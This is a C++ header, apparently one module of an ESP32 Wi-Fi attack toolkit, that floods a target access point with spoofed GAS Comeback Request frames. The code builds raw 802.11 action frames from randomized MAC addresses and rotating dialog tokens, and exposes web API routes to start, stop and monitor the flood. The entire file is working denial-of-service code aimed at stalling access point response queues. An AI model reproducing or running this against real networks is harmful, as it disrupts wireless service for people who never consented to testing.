#pragma once
// gas_attack.h — GAS (Generic Advertisement Service) comeback request flood.
// Triggers GAS Comeback Requests to stall AP response queues.
// Prefix: ga_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

static bool ga_running = false;
static TaskHandle_t ga_task = nullptr;
static volatile uint32_t ga_errors = 0;
static uint8_t ga_bssid[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};
static uint8_t ga_ch = 0;
static uint32_t ga_sent = 0;
static uint32_t ga_max_concurrent = 8;

struct GasDialogSlot {
  uint8_t src[6];
  uint8_t token;
  bool active;
};

static GasDialogSlot ga_slots[16];

static String ga_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

static size_t ga_build_comeback(uint8_t *buf, const uint8_t *dst, const uint8_t *src,
                                uint8_t dialog_token) {
  uint8_t *p = buf;
  // Frame control: action management frame
  *p++ = 0xd4;
  *p++ = 0x00;
  *p++ = 0x3a;
  *p++ = 0x01;
  memcpy(p, dst, 6);
  p += 6;
  memcpy(p, src, 6);
  p += 6;
  memcpy(p, dst, 6);
  p += 6;
  *p++ = 0x00;
  *p++ = 0x00;

  // Public Action: GAS Comeback Request (action=0x0c)
  *p++ = 0x04;  // Public category
  *p++ = 0x0c;  // GAS Comeback Request
  *p++ = dialog_token;

  return (size_t)(p - buf);
}

static void ga_run(void *) {
  uint8_t frame[64];
  ga_errors = 0;

  // Initialize dialog slots with randomized MACs
  for (uint32_t i = 0; i < ga_max_concurrent && i < 16; i++) {
    esp_fill_random(ga_slots[i].src, 6);
    ga_slots[i].src[0] = (ga_slots[i].src[0] & 0xfe) | 0x02;
    ga_slots[i].token = (uint8_t)(i + 1);
    ga_slots[i].active = true;
  }

  while (ga_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }

    for (uint32_t i = 0; i < ga_max_concurrent && i < 16; i++) {
      if (!ga_slots[i].active)
        continue;

      size_t n = ga_build_comeback(frame, ga_bssid, ga_slots[i].src, ga_slots[i].token);
      esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
      if (err != ESP_OK)
        err = esp_wifi_80211_tx(WIFI_IF_STA, frame, n, false);

      if (err == ESP_OK)
        ga_sent++;
      else if (++ga_errors == 1)
        Serial.printf("[gas_attack] TX: %s\n", esp_err_to_name(err));

      // Rotate token and occasionally rotate MAC
      ga_slots[i].token++;
      if (ga_slots[i].token == 0) {
        ga_slots[i].token = 1;
        esp_fill_random(ga_slots[i].src, 6);
        ga_slots[i].src[0] = (ga_slots[i].src[0] & 0xfe) | 0x02;
      }
    }

    vTaskDelay(pdMS_TO_TICKS(5));
  }
  ga_task = nullptr;
  vTaskDelete(nullptr);
}

static bool ga_start(const String &q) {
  String bs = ga_get(q, "bssid");
  if (bs.length() != 17)
    return false;
  unsigned _b[6] = {0};
  if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &_b[0], &_b[1], &_b[2], &_b[3], &_b[4], &_b[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++)
    ga_bssid[i] = (uint8_t)_b[i];

  String ch = ga_get(q, "ch");
  if (ch.length())
    ga_ch = ch.toInt();
  String mc = ga_get(q, "concurrent");
  if (mc.length()) {
    uint32_t v = mc.toInt();
    ga_max_concurrent = (v < 1) ? 1 : (v > 16) ? 16 : v;
  }

  if (ga_ch)
    esp_wifi_set_channel(ga_ch, WIFI_SECOND_CHAN_NONE);
  ga_sent = 0;
  ga_errors = 0;
  ga_running = true;
  xTaskCreate(ga_run, "gas_attack", 4096, nullptr, 5, &ga_task);
  return true;
}

static void ga_stop() {
  ga_running = false;
}

static void ga_routes() {
  extern WebServer server;
  server.on("/api/gas_attack/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("gas_attack", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/gas_attack/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("gas_attack");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/gas_attack/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(ga_running ? 1 : 0) + ",\"sent\":" + String(ga_sent) +
                    ",\"errors\":" + String(ga_errors) +
                    ",\"concurrent\":" + String(ga_max_concurrent) + "}");
  });
}
